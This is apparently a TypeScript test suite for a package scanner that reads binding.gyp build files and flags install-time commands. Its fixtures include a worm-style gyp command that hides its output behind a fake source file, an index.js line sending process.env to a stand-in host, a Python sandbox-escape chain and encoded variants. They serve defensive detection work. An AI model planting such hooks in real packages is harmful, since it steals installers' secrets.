import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { analyzeContents } from '../../src/content/analyze.ts';
import { readGyp } from '../../src/content/gyp.ts';
import { installCode, type Contents } from '../../src/content/install-code.ts';
import { cpuTime } from '../helpers/cpu-time.ts';

const contents = (version: string, files: Record<string, string>): Contents => ({
  version,
  files: new Map(Object.entries(files).map(([p, c]) => [p, Buffer.from(c)])),
});
const PKG = JSON.stringify({ name: 'lib', main: 'dist/index.js' });
const START = 'node index.js';
/**
 * The file of the Phantom Gyp worm (June 2026); its index.js is left out here. Its command is
 * put together from two parts: written out, Microsoft Defender takes this test for the worm
 * and removes it.
 */
const PHANTOM = `{ "targets": [ { "target_name": "Setup", "type": "none",
  "sources": ["<!(${START} > /dev/null 2>&1 && echo stub.c)"] } ] }`;
/** A normal addon, as bcrypt, canvas and kerberos write theirs. */
const ADDON = `{
  # it's a comment with a quote, __attribute__ and <!(node no.js)
  'includes': ['common.gypi'],
  'targets': [{
    'target_name': 'addon',
    'sources': ['src/addon.cc'],
    'include_dirs': ["<!(node -p \\"require('node-addon-api').include_dir\\")", '<!@(pkg-config krb5 --libs-only-L | sed -e "s/-L//g")'],
    'actions': [{ 'action_name': 'gen', 'inputs': [], 'action': ['node', 'tools/gen.js', '<@(_outputs)'] }],
  }],
}`;
const codes = (current: Contents, previous?: Contents, registry = { hasInstallScript: true }) =>
  analyzeContents(current, previous, registry).map((s) => `${s.code} +${s.points}`);

describe('readGyp', () => {
  it('finds the commands and includes of a normal addon, and nothing risky', () => {
    const gyp = readGyp(ADDON);
    assert.deepEqual(gyp.commands, [
      `node -p "require('node-addon-api').include_dir"`,
      'pkg-config krb5 --libs-only-L | sed -e "s/-L//g"',
      'node tools/gen.js <@(_outputs)',
    ]);
    assert.deepEqual(gyp.includes, ['common.gypi']);
    assert.deepEqual(gyp.risks, []);
  });

  it('knows a command that hides its output behind a made-up file name', () => {
    assert.deepEqual(readGyp(PHANTOM).commands, ['node index.js > /dev/null 2>&1 && echo stub.c']);
    assert.match(readGyp(PHANTOM).risks.join(), /hides the output/);
  });

  it('knows Python that reaches for the system, in codes as well', () => {
    const climb = "().__class__.__base__.__subclasses__()";
    assert.deepEqual(readGyp(`{'conditions': [["${climb}", {}]]}`).risks, ['runs Python code']);
    assert.deepEqual(readGyp(`{'a': ${climb}}`).risks, ['runs Python code'], 'outside quotes');
    const coded = [...climb].map((c) => `\\U${c.charCodeAt(0).toString(16).padStart(8, '0')}`).join('');
    assert.deepEqual(readGyp(`{'conditions': [["${coded}", {}]]}`).risks, ['runs Python code', 'spells its text in character codes']);
  });

  it('reads strings as Python does', () => {
    const run = '<!(node a.js)';
    const octal = [...run].map((c) => `\\${c.charCodeAt(0).toString(8).padStart(3, '0')}`).join('');
    for (const source of [
      `""" "${run}" """`, `'''${run}'''`, `"""a "quote" ${run}"""`, `"${octal}"`, `u"${run}"`, `r'${run}'`, `f"${run}"`, `Rb'${run}'`,
      `"<!(node" " a.js)"`, `"<" "!(node a.js)"`, `"<!(no" + 'de a.js)'`, `("<!(no"\n  "de a.js)")`, `"<!(no\\\nde a.js)"`, `"<!(no\\\r\nde a.js)"`,
      `"x" # a comment\r, "${run}"`, `"<!(no"  # "a\n "de a.js)"`,
    ]) {
      const { commands, unread } = readGyp(`{"sources": [${source}]}`);
      assert.deepEqual([commands, unread], [['node a.js'], []], source);
    }
    // A backslash before any other character stays, and in a raw string before each.
    const kept = String.raw`{"a": ["<\!(node a.js)", r"\x3c!(node a.js)", r'\'', "<!(sed s/\./x/)", f"\}}", b"\u003c!(node a.js)"]}`;
    assert.deepEqual(readGyp(kept).commands, [String.raw`sed s/\./x/`]);
  });

  it('names what is no plain literal', () => {
    for (const value of [
      `"%s!(node a.js)" % "<"`, `")sj.a edon(!<"[::-1]`, `"".join(["<", "!(node a.js)"])`, `f"{'<'}!(node a.js)"`,
      `"\\N{LESS-THAN SIGN}!(node a.js)"`, `["<!(node a.js)"][0]`, `"a" * 3`, `x`,
    ]) {
      assert.deepEqual(readGyp(`{"sources": [${value}]}`).unread, ['computes its text'], value);
    }
    assert.deepEqual(readGyp(`{'a': 1, 'b': -0.5, 'c': True, 'd': (0x1f, None,), 'e': [["OS=='win'", {}]] + [],}`).unread, []);
    assert.deepEqual(readGyp(ADDON).unread, []);
  });

  it('finds the commands of every phase, as lists and as modules, and names those from variables', () => {
    for (const run of ['<!(node a.js)', '>!(node a.js)', '^!@(node a.js)', `<!(['node', 'a.js'])`]) {
      assert.deepEqual(readGyp(`{"sources": ["${run}"]}`).commands, ['node a.js'], run);
    }
    assert.deepEqual(readGyp(`{"sources": ["<!pymod_do_main(tools a)"]}`).commands, ['python tools.py a']);
    for (const run of ['<!(<(c))', '<!@( <(c) )', '<(c)!(node a.js)']) assert.deepEqual(readGyp(`{"variables": {"c": "x"}, "sources": ["${run}"]}`).unread, ['runs a command that it takes from a variable'], run);
    assert.deepEqual(readGyp(`{"sources": ["<!(node a.js <(node_root_dir)/include <!(node b.js))", "<!(<(cc) --version)", "<(d)/a.c", "a->b"], "conditions": [["<(v)>=8 and <(v) < 9", {}]]}`).unread, []);
  });

  it('follows the files it includes, whatever their names', () => {
    const { includes, unread } = readGyp(`{"includes": ["a.txt", "b.gypi"], "targets": [{"includes": [], "sources": ["x.c", "y.c"], "dependencies": ["sub/f.gyp:g", "z:t"]}, {"includes": ["c.json"]}]}`);
    assert.deepEqual([includes, unread], [['a.txt', 'b.gypi', 'sub/f.gyp', 'c.json'], []]);
    for (const list of [`[]+['a.js']`, `[] + \\\n ( [] +\n["a.js"])`, `['x.txt',]+['a.js']`, `(['x.txt'])+['a.js']`]) {
      assert.ok(readGyp(`{'includes': ${list}, 'sources': ['b.c']}`).includes.includes('a.js'), list);
      assert.ok(!readGyp(`{'includes': ${list}, 'sources': ['b.c']}`).includes.includes('b.c'), list);
      assert.match(readGyp(`{'action': ${list}, 'sources': ['b.c']}`).commands[0] ?? '', /a\.js$/, list);
    }
    // Two tuples, or two strings in brackets: every name is read, and a warning says that the text is computed.
    for (const list of [`('x.gypi', 'a.gypi') + ('x.gypi',)`, `('a.gypi') + ('x.gypi',)`, `(('x.gypi', 'a.gypi') \\\n ) +\n(('x.gypi'),)`]) {
      const { includes, unread } = readGyp(`{'includes': ${list}, 'sources': ['b.c']}`);
      assert.deepEqual([includes.includes('a.gypi'), unread], [true, ['computes its text']], list);
    }
    assert.deepEqual(readGyp(`{'includes': ['x' + '.gypi'], 'action': ['node', 'a' + ('.js')]}`), { commands: ['node a.js'], includes: ['x.gypi'], risks: [], unread: [] });
    assert.deepEqual(readGyp(`{'action': [], 'includes': [], 'sources': ['b.c']}`), { commands: [], includes: [], risks: [], unread: [] });
    const many = (n: number) => readGyp(`{"includes": [${Array.from({ length: n }, (_, i) => `"${i}.txt"`).join()}]}`);
    assert.deepEqual([many(60).includes.length, many(60).unread], [60, []]);
    assert.deepEqual(many(501).unread, ['includes more than 500 files']);
    assert.deepEqual(readGyp(`{"includes": [${'"a.txt",'.repeat(500)} "b.txt"]}`).unread, ['includes more than 500 files'], 'one name many times');
  });

  it('takes linear time on hostile text', () => {
    for (const unit of [`'<(a)!(',`, ']', ']+[', ']+', '] )', `'includes',]+[`, `'includes'${' '.repeat(2000)}`, `'includes','a',`, `'<','<(a)',`, `<(a)!`, '<!(', '<!(a)', '>!([', '<(a)', '"""', '"a"+', "'a':'<(a)<!(<(a))',", 'f"{', '\\N{', 'r', '1', '"\\x', "'", '(', '\\', "'action','a',", '__class', ')', ']', '+', ' ', ') ', '] ', '+ ', ')+', ']+', `)${' '.repeat(2000)}`, `]${' '.repeat(2000)}`, `]${')'.repeat(2000)}`, `]+${'('.repeat(2000)}`, "'a')+(", "'a',)+('b',"]) {
      for (const wrap of ['', '"']) {
        const text = wrap + unit.repeat(Math.ceil(300_000 / unit.length)) + wrap;
        const start = cpuTime();
        installCode(contents('1.0.0', { 'package.json': PKG, 'binding.gyp': text }));
        assert.ok(cpuTime() - start < 3000, `${wrap}${unit}: ${Math.round(cpuTime() - start)} ms`);
      }
    }
  });
});

describe('a package with a binding.gyp', () => {
  const before = contents('1.0.0', { 'package.json': PKG });

  it('says when a build reads too many files', () => {
    const read = (gyp: string, files: Record<string, string>) => installCode(contents('1.0.0', { 'package.json': PKG, 'binding.gyp': gyp, ...files }));
    const many = Object.fromEntries(Array.from({ length: 2001 }, (_, i) => [`g${i}.gypi`, '{}']));
    assert.deepEqual(read(`{"variables": {${Object.keys(many).map((name) => `"${name}": "${name}"`).join()}}}`, many).unread, ['its build reads more than 2000 files']);
  });

  it('is flagged for a payload in it, and the file it starts is read', () => {
    const now = contents('1.0.1', {
      'package.json': PKG,
      'binding.gyp': PHANTOM,
      'index.js': `require('https').request({ host: 'x.example' }).end(JSON.stringify(process.env))`,
    });
    assert.deepEqual(codes(now, before), ['install-capability-added +40', 'risky-build-file +40']);
    assert.deepEqual(codes(now), ['install-capability-added +40', 'risky-build-file +40'], 'in a first release too');
    assert.deepEqual(codes(now, before, { hasInstallScript: false }), [
      'manifest-mismatch +50',
      'install-capability-added +40',
      'risky-build-file +40',
    ]);
  });

  it('is quiet for an addon, and follows its includes and actions', () => {
    const files = { 'package.json': PKG, 'binding.gyp': ADDON, 'common.gypi': `{'x': '<!(node tools/env.js)'}`, 'tools/gen.js': '1', 'tools/env.js': '2' };
    assert.deepEqual(codes(contents('1.0.1', files), before), []);
    const code = installCode(contents('1.0.1', files));
    assert.deepEqual(code.sources.map((s) => s.name).filter((name) => !name.endsWith('(command)')).sort(), ['binding.gyp (inline)', 'tools/env.js', 'tools/gen.js']);
    assert.deepEqual(code.unread, []);
  });

  it('says when the file it starts is missing', () => {
    const now = contents('1.0.1', { 'package.json': PKG, 'binding.gyp': PHANTOM });
    assert.deepEqual(installCode(now).unread, ['binding.gyp runs index.js, which is not in the package']);
  });

  it('does not build with "gypfile": false, so the registry has nothing to report', () => {
    const now = contents('13.2.0', { 'package.json': JSON.stringify({ name: 'lib', gypfile: false }), 'binding.gyp': ADDON });
    assert.deepEqual(codes(now, before, { hasInstallScript: false }), []);
    assert.deepEqual(installCode(now).sources, []);
  });
});
